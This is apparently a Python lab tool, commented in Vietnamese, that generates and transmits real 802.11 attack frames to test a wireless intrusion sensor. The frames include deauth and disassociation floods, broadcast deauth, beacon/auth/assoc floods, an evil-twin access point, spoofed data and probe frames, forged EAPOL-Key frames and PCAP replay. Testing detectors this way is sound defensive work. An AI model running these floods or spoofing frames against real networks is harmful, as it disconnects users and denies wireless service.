#!/usr/bin/env python3
"""Bộ phát khung IEEE 802.11 thật cho demo phòng thí nghiệm.

Nhóm kịch bản:
  flooding       beacon / probe-request / auth / assoc / deauth / disassoc dồn dập
  impersonation  evil-twin kênh khác, probe-response giả, deauth broadcast, data frame mạo danh
  injection      MAC nguồn multicast, IE khai báo dài sai, EAPOL-Key sai, replay PCAP

Khung luôn mang BSSID đích trong addr2/addr3 để bộ lọc `wlan host <BSSID>` của
sensor bắt được. Khung tối đa 1532 byte. Ctrl+C hoặc --duration để dừng.

Chỉ dùng trên mạng và thiết bị thử nghiệm được cấp phép. Cần card thứ hai cho cảm
biến nếu muốn thu lại khung: một card không vừa phát vừa thu trên cùng kênh.
"""
from __future__ import annotations

import argparse
import os
import re
import select
import shutil
import subprocess
import sys
import time

try:
    from scapy.all import (Dot11, Dot11AssoReq, Dot11Auth, Dot11Beacon, Dot11Deauth,
                           Dot11Disas, Dot11ProbeReq, Dot11ProbeResp, RadioTap, Raw,
                           conf, rdpcap, wrpcap)
except ImportError:
    Dot11 = RadioTap = None  # kiểm tra ở main() để import module vẫn an toàn

MAX_FRAME = 1532
BCAST = "ff:ff:ff:ff:ff:ff"
RSN_IE = bytes.fromhex("30140100000fac040100000fac040100000fac020000")


def mac_type(value: str) -> str:
    if not re.fullmatch(r"([0-9a-fA-F]{2}:){5}[0-9a-fA-F]{2}", value):
        raise argparse.ArgumentTypeError(f"MAC không hợp lệ: {value}")
    return value.lower()


def rate_type(value: str) -> float:
    try:
        number = float(value)
    except ValueError:
        raise argparse.ArgumentTypeError("tốc độ phải là số")
    if not 0.05 <= number <= 5000:
        raise argparse.ArgumentTypeError("tốc độ phải trong 0.05..5000 gói/giây")
    return number


def vary(base: str, seq: int) -> str:
    """MAC unicast tăng dần, giữ 3 octet đầu của base."""
    head = [int(x, 16) for x in base.split(":")[:3]]
    tail = (seq + 1) & 0xFFFFFF
    return ":".join(f"{b:02x}" for b in head + [tail >> 16 & 0xFF, tail >> 8 & 0xFF, tail & 0xFF])


def ie_ssid(ssid: bytes) -> bytes:
    return bytes([0, len(ssid)]) + ssid


def ie_rates() -> bytes:
    return bytes([1, 4, 0x82, 0x84, 0x8B, 0x96])


def ie_ds(channel: int) -> bytes:
    return bytes([3, 1, channel])


def caps(security: str) -> str:
    """scapy ghi FlagsField theo bit index; truyền số làm đảo byte capabilities."""
    return "ESS+privacy" if security == "wpa2" else "ESS"


def ies(ssid: bytes, channel: int, security: str, rsn: bool) -> bytes:
    out = ie_ssid(ssid) + ie_rates() + ie_ds(channel)
    return out + (RSN_IE if security == "wpa2" and rsn else b"")


def mgmt(subtype: int, addr1: str, addr2: str, addr3: str, seq: int, body) -> RadioTap:
    dot11 = Dot11(type=0, subtype=subtype, addr1=addr1, addr2=addr2, addr3=addr3)
    dot11.SC = (seq & 0xFFF) << 4
    return RadioTap() / dot11 / body


def data(addr1: str, addr2: str, addr3: str, fcfield: int, seq: int, payload: bytes) -> RadioTap:
    dot11 = Dot11(type=2, subtype=0, FCfield=fcfield, addr1=addr1, addr2=addr2, addr3=addr3)
    dot11.SC = (seq & 0xFFF) << 4
    return RadioTap() / dot11 / Raw(payload)


def beacon(args, seq: int) -> RadioTap:
    ssid = args.ssid.encode()
    bssid = args.bssid
    if args.vary_ssid:
        ssid = (args.ssid + f"-{seq:05d}").encode()[:32]
    if args.spread_bssid:
        bssid = vary(args.bssid, seq)
    body = Dot11Beacon(cap=caps(args.security), beacon_interval=100) / Raw(
        ies(ssid, args.channel, args.security, True))
    return mgmt(8, BCAST, bssid, bssid, seq, body)


def probe_request(args, seq: int) -> RadioTap:
    sta = vary(args.sta, seq) if args.spread_sta else args.sta
    body = Dot11ProbeReq() / Raw(ies(args.ssid.encode(), args.channel, args.security, False))
    # addr3 broadcast trên thực tế; đặt BSSID để bộ lọc "wlan host" vẫn bắt.
    return mgmt(4, BCAST, sta, args.bssid, seq, body)


def auth(args, seq: int) -> RadioTap:
    sta = vary(args.sta, seq) if args.spread_sta else args.sta
    return mgmt(11, args.bssid, sta, args.bssid, seq, Dot11Auth(algo=0, seqnum=1, status=0))


def assoc(args, seq: int) -> RadioTap:
    sta = vary(args.sta, seq) if args.spread_sta else args.sta
    body = Dot11AssoReq(cap="ESS+privacy", listen_interval=10) / Raw(
        ie_ssid(args.ssid.encode()) + ie_rates())
    return mgmt(0, args.bssid, sta, args.bssid, seq, body)


def deauth(args, seq: int) -> RadioTap:
    receiver = BCAST if args.target == "broadcast" else vary(args.sta, seq)
    return mgmt(12, receiver, args.bssid, args.bssid, seq, Dot11Deauth(reason=args.reason))


def disas(args, seq: int) -> RadioTap:
    receiver = BCAST if args.target == "broadcast" else vary(args.sta, seq)
    return mgmt(10, receiver, args.bssid, args.bssid, seq, Dot11Disas(reason=args.reason))


def probe_response(args, seq: int) -> RadioTap:
    receiver = BCAST if args.target == "broadcast" else vary(args.sta, seq)
    body = Dot11ProbeResp(cap=caps(args.security), beacon_interval=100) / Raw(
        ies(args.ssid.encode(), args.channel, args.security, True))
    return mgmt(5, receiver, args.bssid, args.bssid, seq, body)


def spoof_data(args, seq: int) -> RadioTap:
    sta = vary(args.sta, seq) if args.spread_sta else args.sta
    return data(args.bssid, sta, args.bssid, 0x01, seq, b"\xaa\xaa\x03\x00\x00\x00\x08\x00SPOOFED-DEMO")


def bad_mac(args, seq: int) -> RadioTap:
    return mgmt(12, args.bssid, "01:80:c2:00:00:00", args.bssid, seq, Dot11Deauth(reason=args.reason))


def malformed_ie(args, seq: int) -> RadioTap:
    """IE khai báo dài 255 nhưng không có byte theo sau."""
    body = Dot11Beacon(cap="ESS", beacon_interval=100) / Raw(
        ie_ssid(args.ssid.encode()) + bytes([250, 255]))
    return mgmt(8, BCAST, args.bssid, args.bssid, seq, body)


def bssid_mismatch(args, seq: int) -> RadioTap:
    """Data frame có addr3 khác BSSID hợp lệ - dấu hiệu chèn ngoài ngữ cảnh."""
    sta = vary(args.sta, seq) if args.spread_sta else args.sta
    return data(args.bssid, sta, vary(args.bssid, seq + 0x1000), 0x01, seq,
                b"\xaa\xaa\x03\x00\x00\x00\x08\x00BSSID-MISMATCH")


def dup_seq(args, seq: int) -> RadioTap:
    """Lặp cùng một probe-response với sequence number giữ nguyên - kiểu replay."""
    receiver = BCAST if args.target == "broadcast" else vary(args.sta, seq)
    body = Dot11ProbeResp(cap=caps(args.security), beacon_interval=100) / Raw(
        ies(args.ssid.encode(), args.channel, args.security, True))
    return mgmt(5, receiver, args.bssid, args.bssid, 0x7FF, body)


def eapol(args, seq: int) -> RadioTap:
    """EAPOL-Key type 2 với protected bit, không đúng trạng thái 4-way."""
    body = (b"\xaa\xaa\x03\x00\x00\x00\x88\x8e"
            + b"\x02\x03\x00\x5f"   # EAPOL v2, type 2 Key, length 95
            + b"\x01" + bytes(94))
    return data(args.bssid, args.sta, args.bssid, 0x41, seq, body)


def replay(args, seq: int) -> RadioTap:
    return args.replay_frames[seq % len(args.replay_frames)]


GROUPS = {
    "flooding": ["beacon-flood", "probe-flood", "auth-flood", "assoc-flood",
                 "deauth-flood", "disas-flood"],
    "impersonation": ["evil-twin", "probe-spoof", "bcast-deauth", "data-spoof"],
    "injection": ["bad-mac", "bssid-mismatch", "eapol-inject", "dup-seq", "replay"],
    # Khung cố ý hỏng cấu trúc: bộ phân tích từ chối cả tệp, chỉ dùng khi demo
    # hành vi fail-closed của cảm biến, không chạy lẫn với nhóm khác.
    "malformed": ["malformed-ie"],
}
# overrides: spread_sta / spread_bssid / target / vary_ssid
SCENARIOS = {
    "beacon-flood": (beacon, {"vary_ssid": True, "spread_bssid": False, "spread_sta": False}),
    "probe-flood": (probe_request, {"spread_sta": True, "spread_bssid": False}),
    "auth-flood": (auth, {"spread_sta": True, "spread_bssid": False}),
    "assoc-flood": (assoc, {"spread_sta": True, "spread_bssid": False}),
    "deauth-flood": (deauth, {"spread_sta": True, "target": "unicast"}),
    "disas-flood": (disas, {"spread_sta": True, "target": "unicast"}),
    "evil-twin": (beacon, {"vary_ssid": False, "spread_bssid": False}),
    "probe-spoof": (probe_response, {"spread_sta": True, "target": "unicast"}),
    "bcast-deauth": (deauth, {"spread_sta": False, "target": "broadcast"}),
    "data-spoof": (spoof_data, {"spread_sta": True}),
    "bad-mac": (bad_mac, {}),
    "bssid-mismatch": (bssid_mismatch, {"spread_sta": True}),
    "eapol-inject": (eapol, {}),
    "dup-seq": (dup_seq, {"spread_sta": True, "target": "broadcast"}),
    "replay": (replay, {}),
    "malformed-ie": (malformed_ie, {}),
}
DEFAULTS = {"spread_sta": True, "spread_bssid": False, "target": "unicast", "vary_ssid": False}


def pick(args) -> list[str]:
    if args.group == "all":
        # malformed cố ý làm hỏng cả tệp phân tích nên tách khỏi "all".
        names = [n for g in ("flooding", "impersonation", "injection") for n in GROUPS[g]]
    elif args.group in GROUPS:
        names = list(GROUPS[args.group])
    elif args.group in SCENARIOS and not args.scenario:
        names = [args.group]
    else:
        raise SystemExit(f"nhóm không hợp lệ: {args.group}")
    if args.scenario:
        if args.scenario not in names:
            raise SystemExit(f"scenario {args.scenario} không thuộc {args.group}")
        names = [args.scenario]
    return names


def apply(args, name: str) -> None:
    for key, value in {**DEFAULTS, **SCENARIOS[name][1]}.items():
        setattr(args, key, value)
    args.channel = args.base_channel
    if name == "evil-twin":
        # Trùng SSID/BSSID nhưng khác kênh: dấu hiệu evil-twin rõ nhất.
        args.channel = args.evil_channel or (args.base_channel % 196) + 5


def set_channel(iface: str, channel: int) -> bool:
    """Đổi kênh card. Trả về False khi không đổi được để caller dừng êm."""
    if os.geteuid() != 0 or not shutil.which("iw"):
        return False
    try:
        subprocess.run(["iw", "dev", iface, "set", "channel", str(channel)],
                       check=True, capture_output=True, text=True)
        return True
    except subprocess.CalledProcessError as exc:
        print(f"[!] không đổi được kênh {channel}: {exc.stderr.strip()}", flush=True)
        return False


def current_channel(iface: str) -> int | None:
    """Kênh card đang giữ, đọc từ iw. None khi không đọc được."""
    try:
        out = subprocess.run(["iw", "dev", iface, "info"],
                             capture_output=True, text=True, check=True).stdout
    except (OSError, subprocess.CalledProcessError):
        return None
    found = re.search(r"channel\s+(\d+)", out)
    return int(found.group(1)) if found else None


def verify_live_channel(iface: str, expected: int) -> None:
    """App Live khoá tần số; card lệch kênh thì app dừng với wrong_channel."""
    held = current_channel(iface)
    if held is None:
        print(f"[!] không đọc được kênh {iface}; app có thể đang giữ kênh khác. "
              f"Chạy 'iw dev {iface} info' để kiểm tra.", flush=True)
    elif held != expected:
        raise SystemExit(
            f"live-monitor: card đang ở kênh {held}, app đăng ký kênh {expected}. "
            f"Thêm --channel {held} để khớp, hoặc tool sẽ làm app dừng với wrong_channel.")


def check_loopback(sock, args, probes: int = 40, wait: float = 2.0) -> int | None:
    """Đếm khung chính card phát rồi thu lại được.

    Cùng một card vừa phát vừa thu chỉ hữu ích khi driver lặp khung TX vào
    monitor socket. Trả về số khung thu lại, hoặc None khi không kiểm tra được
    (select không dùng được trên socket này).
    """
    if not hasattr(sock, "fileno"):
        return None
    for seq in range(probes):
        sock.send(beacon(args, seq))
    seen = 0
    deadline = time.monotonic() + wait
    try:
        while True:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                break
            ready, _, _ = select.select([sock], [], [], remaining)
            if not ready:
                break
            frame = sock.recv()
            if frame is None:
                break
            try:
                dot11 = frame[Dot11]
            except (IndexError, AttributeError):
                continue
            if args.bssid in {dot11.addr1, dot11.addr2, dot11.addr3}:
                seen += 1
    except (OSError, ValueError):
        return None
    return seen


def approve(args) -> None:
    if not 1 <= args.channel <= 196:
        raise SystemExit("kênh ngoài 1..196")
    if args.count < 1 or args.rounds < 1:
        raise SystemExit("count/rounds phải >= 1")
    if not 0 <= args.reason <= 65535:
        raise SystemExit("reason ngoài 0..65535")
    if args.evil_channel is not None and not 1 <= args.evil_channel <= 196:
        raise SystemExit("evil-channel ngoài 1..196")
    if len(args.ssid.encode()) > 32:
        raise SystemExit("SSID dài quá 32 byte")


def main(argv: list[str] | None = None) -> int:
    p = argparse.ArgumentParser(description="Phát khung 802.11 thật cho demo phòng lab.")
    p.add_argument("group", help="flooding | impersonation | injection | malformed | all "
                                "| tên kịch bản")
    p.add_argument("scenario", nargs="?", default=None, help="chạy riêng một kịch bản")
    p.add_argument("--iface", required=True, help="card monitor-mode, ví dụ wlan1mon")
    p.add_argument("--bssid", required=True, type=mac_type, help="BSSID AP đích")
    p.add_argument("--sta", default="02:aa:bb:cc:dd:ee", type=mac_type, help="MAC trạm giả")
    p.add_argument("--ssid", default="WiFi-Sentinel-Demo", help="SSID trong khung (<=32 byte)")
    p.add_argument("--channel", type=int, default=6, help="kênh 1..196")
    p.add_argument("--evil-channel", type=int, default=None, help="kênh riêng cho evil-twin")
    p.add_argument("--security", choices=["open", "wpa2"], default="wpa2")
    p.add_argument("--reason", type=int, default=7, help="reason code deauth/disas")
    p.add_argument("--rate", type=rate_type, default=50.0, help="gói/giây")
    p.add_argument("--count", type=int, default=200, help="số khung mỗi kịch bản")
    p.add_argument("--duration", type=float, default=None, help="dừng sau N giây")
    p.add_argument("--rounds", type=int, default=1, help="lặp lại toàn bộ kịch bản")
    p.add_argument("--spread-bssid", action="store_true",
                   help="beacon mang BSSID tăng dần (không khớp wlan host)")
    p.add_argument("--replay-file", help="PCAP nguồn cho kịch bản replay")
    p.add_argument("--no-follow-channel", action="store_true",
                   help="không tự đổi kênh card theo từng kịch bản")
    p.add_argument("--live-monitor", action="store_true",
                   help="app đang Live: giữ kênh card, chỉ chạy kịch bản cùng kênh, "
                        "kiểm tra card có tự thu khung mình phát")
    p.add_argument("--write-pcap", metavar="PATH",
                   help="ghi các khung thành PCAP cho tab Phát lại, không gửi")
    p.add_argument("--dry-run", action="store_true", help="in kích thước và hex, không gửi")
    args = p.parse_args(argv)
    if Dot11 is None:
        raise SystemExit("cần scapy: sudo apt install python3-scapy")

    approve(args)
    args.base_channel = args.channel
    names = pick(args)
    if args.live_monitor:
        dropped = [n for n in names if n == "evil-twin"]
        names = [n for n in names if n != "evil-twin"]
        if dropped:
            print("[i] live-monitor: bỏ evil-twin (đổi sang kênh khác sẽ làm app dừng "
                  "với wrong_channel). Dùng lúc app đã dừng nếu muốn demo evil-twin.",
                  flush=True)
        if not names:
            raise SystemExit("live-monitor: không còn kịch bản nào cùng kênh với app")
    args.vary_ssid = False
    args.replay_frames = []
    if "replay" in names:
        if not args.replay_file:
            names.remove("replay")
            print("[i] bỏ qua replay: chưa có --replay-file", flush=True)
        else:
            try:
                args.replay_frames = list(rdpcap(args.replay_file))
            except (OSError, ValueError) as exc:
                raise SystemExit(f"không đọc được {args.replay_file}: {exc}") from None
            if not args.replay_frames:
                raise SystemExit("PCAP rỗng")
        if not names:
            raise SystemExit("không còn kịch bản để chạy")

    if args.dry_run or args.write_pcap:
        built = []
        stamp = time.time()
        stride = 1.0 / args.rate
        for name in names:
            apply(args, name)
            fn = SCENARIOS[name][0]
            count = min(args.count, 3) if args.dry_run else args.count
            for seq in range(count):
                frame = fn(args, seq)
                if len(bytes(frame)) > MAX_FRAME:
                    raise SystemExit(f"{name}: vượt {MAX_FRAME}B")
                # Đặt thời gian theo --rate để tab Phát lại tua đúng nhịp thật,
                # thay vì dồn 2800 khung vào một giây.
                frame.time = stamp
                stamp += stride
                built.append(frame)
                if args.dry_run:
                    print(f"{name} seq={seq} len={len(bytes(frame))} {bytes(frame).hex()}")
        if args.write_pcap:
            wrpcap(args.write_pcap, built)
            print(f"[+] đã ghi {len(built)} khung → {args.write_pcap}", flush=True)
        return 0

    conf.iface = args.iface
    try:
        socket = conf.L2socket(iface=args.iface)
    except PermissionError:
        raise SystemExit("không mở được raw socket: chạy bằng sudo và kiểm tra card "
                         "đã ở monitor mode") from None
    except OSError as exc:
        raise SystemExit(f"không mở được {args.iface}: {exc}") from None

    if args.live_monitor:
        verify_live_channel(args.iface, args.base_channel)
        seen = check_loopback(socket, args)
        if seen is None:
            print("[i] không kiểm tra được loopback trên socket này; tiếp tục phát.", flush=True)
        elif seen == 0:
            print("[!] card KHÔNG tự thu khung nó vừa phát (0/40). App sẽ không thấy các "
                  "khung dưới đây. Cần card thứ hai làm sensor, hoặc dùng --write-pcap "
                  "rồi phân tích ngoại tuyến.", flush=True)
        else:
            print(f"[+] loopback: thu lại {seen}/40 khung tự phát — app sẽ thấy dữ liệu.",
                  flush=True)

    started = time.monotonic()
    sent = 0
    try:
        for _ in range(args.rounds):
            for name in names:
                apply(args, name)
                fn = SCENARIOS[name][0]
                if (not args.no_follow_channel and not args.live_monitor
                        and not set_channel(args.iface, args.channel)):
                    print(f"[!] {name}: card không nhận kênh {args.channel}, giữ kênh cũ. "
                          "Khung có thể không tới được sensor đang khóa tần số.", flush=True)
                print(f"[+] {name}: {args.count} khung @ {args.rate:g}/s "
                      f"kênh {args.channel} → {args.iface}", flush=True)
                interval = 1.0 / args.rate
                deadline = time.monotonic()
                for seq in range(args.count):
                    if args.duration and time.monotonic() - started >= args.duration:
                        raise KeyboardInterrupt
                    frame = fn(args, seq)
                    if len(bytes(frame)) > MAX_FRAME:
                        raise SystemExit(f"{name}: vượt {MAX_FRAME}B")
                    socket.send(frame)
                    sent += 1
                    deadline += interval
                    pause = deadline - time.monotonic()
                    if pause > 0:
                        time.sleep(pause)
    except KeyboardInterrupt:
        print("\n[!] dừng theo yêu cầu", flush=True)
    except OSError as exc:
        raise SystemExit(f"lỗi phát trên {args.iface}: {exc}") from None
    finally:
        socket.close()
        elapsed = time.monotonic() - started
        rate = sent / elapsed if elapsed else 0.0
        print(f"[+] đã gửi {sent} khung trong {elapsed:.1f}s ({rate:.1f} khung/s)",
              flush=True)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
